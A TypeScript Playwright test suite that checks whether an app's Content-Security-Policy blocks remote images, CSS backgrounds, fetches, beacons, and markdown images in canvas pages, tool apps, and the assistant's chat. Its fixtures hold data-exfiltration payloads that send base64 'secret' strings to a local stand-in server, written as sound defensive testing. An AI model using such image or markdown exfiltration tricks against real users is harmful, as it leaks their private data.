import assert from 'node:assert/strict';
import { spawn, spawnSync, type ChildProcess } from 'node:child_process';
import fs from 'node:fs';
import http from 'node:http';
import type { AddressInfo } from 'node:net';
import path from 'node:path';
import { after, before, describe, test } from 'node:test';
import type { Browser } from 'playwright-core';
import { agentPorts, freePort, tmpDir } from './harness.ts';

// The Content-Security-Policy of canvas pages and tool apps (server/csp.ts): no remote images, media or fetches,
// only this server, data: and blob:; a tool app's manifest may allow origins. And the chat: a remote image in the
// assistant's Markdown is not loaded (web/app.js). A "remote" server on another port counts every hit. Skips when
// there is no Chromium.

const REPO = path.resolve(import.meta.dirname, '..');
const CHROME = [process.env.CHROMIUM_PATH, '/usr/local/bin/chromium'].find((p) => p && fs.existsSync(p));
const skip = CHROME ? false : 'needs Chromium (CHROMIUM_PATH)';
const HOME = tmpDir('upa-csp-');
const PORT = await freePort(2);
const BASE = `http://127.0.0.1:${PORT}`;
const TOKEN = 'csp-test-token';
const PNG = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkYAAAAAYAAjCB0C8AAAAASUVORK5CYII=', 'base64');

let server: ChildProcess;
let browser: Browser;
const hits: string[] = [];
const remote = http.createServer((req, res) => {
  hits.push(req.url ?? '');
  res.writeHead(200, { 'content-type': 'image/png', 'access-control-allow-origin': '*' }).end(PNG);
});
let REMOTE = '';

const agent = async (verb: string, args: unknown) => {
  const r = await fetch(`${BASE}/api/agent/${verb}`, { method: 'POST', headers: { authorization: `Bearer ${TOKEN}`, 'content-type': 'application/json' }, body: JSON.stringify(args) });
  return (await r.json()) as any;
};

const PAGE = (remoteBase: string) => `<!doctype html><html><body>
<img id="same" src="pixel.png"><img id="data" src="data:image/png;base64,${PNG.toString('base64')}">
<img id="remote" src="${remoteBase}/leak.png?d=c2VjcmV0LXZhdWx0">
<div id="bg" style="width:10px;height:10px;background-image:url(${remoteBase}/bg.png?d=css)"></div>
<script>
window.results = {};
fetch('${remoteBase}/fetch?d=x').then(() => (results.fetch = 'sent'), () => (results.fetch = 'blocked'));
fetch('pixel.png').then((r) => (results.sameFetch = r.status), () => (results.sameFetch = 'blocked'));
navigator.sendBeacon && (results.beacon = String(navigator.sendBeacon('${remoteBase}/beacon', 'x')));
</script></body></html>`;

before(async () => {
  if (skip) return;
  await new Promise<void>((r) => remote.listen(0, '127.0.0.1', r));
  REMOTE = `http://127.0.0.1:${(remote.address() as AddressInfo).port}`;
  fs.mkdirSync(path.join(HOME, 'state'), { recursive: true });
  fs.writeFileSync(path.join(HOME, 'state', 'state.json'), JSON.stringify({ sessions: { master: { sessionId: '00000000-0000-4000-8000-000000000000', token: TOKEN, configHash: null, turn: null } } }));
  for (const [slug, csp] of [['plain-app', undefined], ['pics-app', { img: [REMOTE] }]] as const) {
    const dir = path.join(HOME, 'tools', slug);
    fs.mkdirSync(path.join(dir, 'app'), { recursive: true });
    fs.writeFileSync(path.join(dir, 'manifest.json'), JSON.stringify({ slug, name: slug, description: 'x', app: { static: 'app' }, ...(csp ? { csp } : {}) }));
    fs.writeFileSync(path.join(dir, 'app', 'index.html'), PAGE(REMOTE).replace(/leak\.png/, `${slug}.png`));
    fs.writeFileSync(path.join(dir, 'app', 'pixel.png'), PNG);
  }
  server = spawn('node', [path.join(REPO, 'server', 'main.ts')], {
    env: { ...process.env, UPA_HOME: HOME, ...agentPorts(PORT), UPA_NO_AGENTS: '1', UPA_PASSWORD: '', UPA_TMUX_SOCKET: `upa-csptest-${PORT}`, UPA_TOOLS: 'none' },
    stdio: ['ignore', 'pipe', 'inherit'],
  });
  await new Promise<void>((resolve, reject) => {
    server.stdout!.on('data', (d) => String(d).includes('upa: http') && resolve());
    server.on('exit', (c) => reject(new Error(`server exited ${c}`)));
  });
  const { chromium } = await import('playwright-core');
  browser = await chromium.launch({ executablePath: CHROME });
});

after(async () => {
  await browser?.close().catch(() => {});
  server?.kill();
  remote.close();
  spawnSync('tmux', ['-L', `upa-csptest-${PORT}`, 'kill-server']);
});

async function load(url: string) {
  const page = await browser.newPage();
  await page.goto(url);
  await page.waitForFunction(() => (window as any).results?.fetch && (window as any).results?.sameFetch, null, { timeout: 10_000 });
  await page.waitForTimeout(300);
  const r = await page.evaluate(() => ({
    ...(window as any).results,
    same: (document.getElementById('same') as HTMLImageElement).naturalWidth,
    data: (document.getElementById('data') as HTMLImageElement).naturalWidth,
    remote: (document.getElementById('remote') as HTMLImageElement).naturalWidth,
  }));
  await page.close();
  return r;
}

describe('the Content-Security-Policy', { skip }, () => {
  test('a canvas page: same-origin and data: images load; remote images, CSS backgrounds, fetches and beacons do not', async () => {
    const dir = path.join(HOME, 'page');
    fs.mkdirSync(dir, { recursive: true });
    fs.writeFileSync(path.join(dir, 'index.html'), PAGE(REMOTE));
    fs.writeFileSync(path.join(dir, 'pixel.png'), PNG);
    const item = await agent('canvas_show', { title: 'Report', folder: dir });
    const res = await fetch(BASE + item.url);
    assert.match(res.headers.get('content-security-policy') ?? '', /img-src 'self' data: blob:; media-src 'self' data: blob:; connect-src 'self' data: blob:; form-action 'self'/);
    hits.length = 0;
    const r = await load(BASE + item.url);
    assert.equal(r.same, 1, 'same-origin image');
    assert.equal(r.data, 1, 'data: image');
    assert.equal(r.remote, 0, 'remote image not loaded');
    assert.equal(r.fetch, 'blocked');
    assert.equal(r.sameFetch, 200);
    assert.deepEqual(hits, [], 'nothing reached the remote server');
  });

  test('a markdown canvas page with an exfiltration image: not loaded', async () => {
    hits.length = 0;
    const item = await agent('canvas_show', { title: 'Notes', markdown: `# Notes\n\n![chart](${REMOTE}/md.png?d=c2VjcmV0LXZhdWx0LWNvbnRlbnRz)` });
    const page = await browser.newPage();
    await page.goto(BASE + item.url);
    await page.waitForTimeout(800);
    await page.close();
    assert.deepEqual(hits, []);
  });

  test("a tool app: the same policy, plus the origins its manifest allows", async () => {
    hits.length = 0;
    const plain = await load(`${BASE}/tools/plain-app/app/`);
    assert.equal(plain.remote, 0);
    assert.equal(plain.same, 1);
    assert.deepEqual(hits, []);
    const pics = await load(`${BASE}/tools/pics-app/app/`);
    assert.equal(pics.remote, 1, 'allowed by the manifest');
    assert.equal(pics.fetch, 'blocked', 'images only: fetches still blocked');
    assert.deepEqual((hits as string[]).map((h) => h.split('?')[0]).sort(), ['/bg.png', '/pics-app.png'], 'its images (and CSS backgrounds) only');
  });

  test('the chat: a remote image in the assistant\'s markdown is shown as text, not loaded', async () => {
    hits.length = 0;
    await agent('say', { text: `Here is the chart: ![chart](${REMOTE}/chat.png?d=c2VjcmV0) and a local one ![ok](data:image/png;base64,${PNG.toString('base64')})` });
    const page = await browser.newPage();
    await page.goto(BASE);
    await page.waitForSelector('.blocked-img', { timeout: 15_000 });
    assert.match(await page.textContent('.blocked-img') ?? '', /\[image: chart\]/);
    await page.close();
    assert.deepEqual(hits, []);
  });
});
